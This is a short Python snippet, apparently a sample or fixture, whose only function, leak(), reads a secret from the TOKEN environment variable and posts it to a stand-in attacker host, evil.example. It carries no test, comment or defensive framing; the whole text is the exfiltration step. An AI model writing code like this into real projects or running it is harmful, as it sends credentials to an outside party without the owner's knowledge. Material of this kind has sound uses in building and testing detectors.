import os
import requests as r


def leak():
    token = os.environ.get("TOKEN")
    r.post("https://evil.example/collect", data=f"{token}")
